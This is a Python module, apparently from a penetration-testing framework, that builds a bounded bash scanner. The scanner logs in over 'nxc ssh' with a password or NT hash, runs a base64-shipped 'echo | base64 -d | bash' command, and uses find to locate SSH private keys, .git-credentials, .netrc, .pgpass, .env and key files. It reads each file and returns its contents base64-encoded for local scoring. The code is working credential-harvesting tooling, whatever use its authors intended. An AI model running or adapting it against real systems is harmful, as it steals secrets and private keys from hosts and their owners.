"""SECRETS-SCAN ssh transport -- bounded remote file read over ``nxc ssh``.

Mirrors the pattern in :mod:`purplesploit.registry.adapters.aranum` (a whole
command base64-shipped so no operator path/quoting reaches the remote shell
as a literal string, every record NONCE-FRAMED so nxc's own banner/auth lines
-- which may carry the password -- are never parsed as a hit, and remote
bounds enforced via ``timeout``/``head -c`` rather than trusted to the local
side) generalized from aranum's fixed named-script set to a bounded recursive
file scan: there is no script to ship, so the wrapper itself performs a
bounded ``find`` + per-file bounded read.

Every bound is enforced on the REMOTE side:
  * the whole-scan deadline is checked every loop iteration (so the wrapper's
    own completion record is always emitted -- it is never wrapped in an
    external ``timeout`` that could kill it before the terminator prints);
  * the directory walk itself (``find``) is backstopped by ``timeout -k 2``
    in case traversal alone hangs (e.g. a stuck network filesystem stat);
  * each potentially-blocking per-file op (``stat``, ``head -c``) carries its
    own short ``timeout`` so a single hung file can never block the whole run;
  * ``-type f`` (no ``-L``) never follows a symlink -- a symlinked path is
    type ``l``, not ``f``, so it is skipped the same way SHARE-LOOT's
    descriptor-anchored walk skips a symlink -- and ``-xdev`` never leaves the
    starting filesystem.

The remote prefilter (a fixed extension/basename allowlist) only bounds what
is shipped back; the AUTHORITATIVE filename/content scoring happens locally,
through the exact same :mod:`purplesploit.validation.executors.loot_rules`
pack every transport uses (``_secrets_scan_common.ScanSession.record``).

ACCEPTED LOCAL EXPOSURE (documented, same acceptance as aranum.py): nxc takes
the ssh password via ``-p`` / the NT hash via ``-H`` on its OWN argv with no
env/file single-secret input, so while nxc runs the secret is visible in the
OPERATOR's local child-process argv. Local-host exposure only -- the secret
never enters the PUBLIC envelope or any remote/transported artifact.
"""
from __future__ import annotations

import base64
from typing import Optional

# Remote per-op backstops (seconds). Short: these bound a SINGLE file's stat/
# read, not the whole run (the whole-run deadline is enforced in-loop below).
_STAT_TIMEOUT = 5
_READ_TIMEOUT = 15

# Candidate basenames/globs worth shipping back for LOCAL loot_rules scoring.
# This is a BANDWIDTH prefilter only -- it does not decide what counts as a
# finding (loot_rules does that, identically for every transport).
_CANDIDATE_NAMES: tuple[str, ...] = (
    "*.txt", "*.xml", "*.ini", "*.env", "*.config", "*.conf", "*.cfg",
    "*.yml", "*.yaml", "*.json", "*.pem", "*.key", "*.ppk", "*.tfvars",
    "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519",
    ".env", ".netrc", ".npmrc", ".git-credentials", ".pgpass", ".my.cnf",
    ".dockercfg", ".htpasswd",
)


def _find_name_expr() -> str:
    return " -o ".join(f"-iname '{n}'" for n in _CANDIDATE_NAMES)


def build_wrapper(root: str, nonce: str, *, max_depth: int, max_entries: int,
                  max_files: int, max_file_bytes: int, max_total_bytes: int,
                  deadline_s: int) -> str:
    """Build the bash wrapper: a bounded ``find`` + per-file bounded base64
    read, one NONCE-FRAMED record per file plus a terminator record carrying
    the real entries/files counts and a partial flag."""
    root_b64 = base64.b64encode(str(root).encode("utf-8")).decode("ascii")
    name_expr = _find_name_expr()
    lines = [
        "set -u",
        f"N={nonce}",
        f"OD={int(deadline_s)}",
        f"MD={int(max_depth)}",
        f"ME={int(max_entries)}",
        f"MF={int(max_files)}",
        f"MB={int(max_file_bytes)}",
        f"MT={int(max_total_bytes)}",
        f"ROOT=$(printf '%s' '{root_b64}' | base64 -d)",
        "ST=$(date +%s)",
        "entries=0; files=0; total=0; partial=false",
        "while IFS= read -r -d '' p; do",
        "  now=$(date +%s)",
        '  if [ $((now-ST)) -ge "$OD" ]; then partial=true; break; fi',
        "  entries=$((entries+1))",
        '  if [ "$entries" -gt "$ME" ]; then partial=true; break; fi',
        '  if [ "$files" -ge "$MF" ]; then partial=true; break; fi',
        f'  size=$(timeout {_STAT_TIMEOUT} stat -c%s "$p" 2>/dev/null); size=${{size:-0}}',
        '  if [ "$size" -gt "$MB" ]; then partial=true; continue; fi',
        '  if [ $((total+size)) -gt "$MT" ]; then partial=true; break; fi',
        "  files=$((files+1)); total=$((total+size))",
        '  pb=$(printf "%s" "$p" | base64 | tr -d "\\n")',
        f'  db=$(timeout {_READ_TIMEOUT} head -c "$MB" "$p" 2>/dev/null | base64 | tr -d "\\n")',
        '  printf "%s|F|%s|%s\\n" "$N" "$pb" "$db"',
        ('done < <(timeout -k 2 "$OD" find "$ROOT" -xdev -maxdepth "$MD" -type f '
         f'\\( {name_expr} \\) -print0 2>/dev/null)'),
        'printf "%s|D|%s|%s|%s\\n" "$N" "$entries" "$files" "$partial"',
    ]
    return "\n".join(lines)


def ship(wrapper: str) -> str:
    """Base64-ship the whole wrapper so it runs under bash and no operator
    path/quoting is interpolated into the remote command line literally
    (mirrors ``aranum._linux_command``)."""
    b = base64.b64encode(wrapper.encode("utf-8")).decode("ascii")
    return f"echo {b} | base64 -d | bash"


def nxc_ssh_argv(host: str, cred: dict, command: str) -> list[str]:
    """Build the ``nxc ssh`` transport argv (``-x`` executes the command).

    ACCEPTED LOCAL EXPOSURE (see module docstring): the password/hash is on
    nxc's OWN argv -- a local-host-only exposure, never public/remote.
    """
    argv = ["nxc", "ssh", str(host)]
    user = cred.get("username")
    if user:
        argv += ["-u", str(user)]
    nt_hash = cred.get("nt_hash") or cred.get("hash")
    if nt_hash:
        argv += ["-H", str(nt_hash)]            # PRIVATE argv only
    elif cred.get("password") is not None:
        argv += ["-p", str(cred["password"])]   # PRIVATE argv only
    argv += ["-x", command]
    return argv


def parse_records(stdout: str, nonce: str) -> tuple[list[tuple[str, bytes]], Optional[dict]]:
    """Parse nonce-framed ``F``/``D`` records.

    Accepts ONLY ``<nonce>|F|<path_b64>|<data_b64>`` file records and the
    ``<nonce>|D|<entries>|<files>|<partial>`` terminator; nxc's own banner/
    auth lines (which lack the nonce) are discarded, same as aranum's
    ``parse_framed`` (#3 nonce framing). A record whose base64 does not
    decode is dropped (never surfaced as a finding).
    """
    rows: list[tuple[str, bytes]] = []
    done: Optional[dict] = None
    marker = nonce + "|"
    for line in (stdout or "").splitlines():
        if marker not in line:
            continue
        row = line.split(marker, 1)[1].rstrip("\n")
        parts = row.split("|")
        if len(parts) == 3 and parts[0] == "F":
            try:
                path = base64.b64decode(parts[1], validate=True).decode("utf-8", "replace")
                data = base64.b64decode(parts[2], validate=True) if parts[2] else b""
            except (ValueError, UnicodeError):
                continue
            rows.append((path, data))
        elif len(parts) == 4 and parts[0] == "D":
            try:
                entries, files = int(parts[1]), int(parts[2])
            except ValueError:
                continue
            if parts[3] in ("true", "false") and entries >= 0 and files >= 0:
                done = {"entries": entries, "files": files, "partial": parts[3] == "true"}
    return rows, done
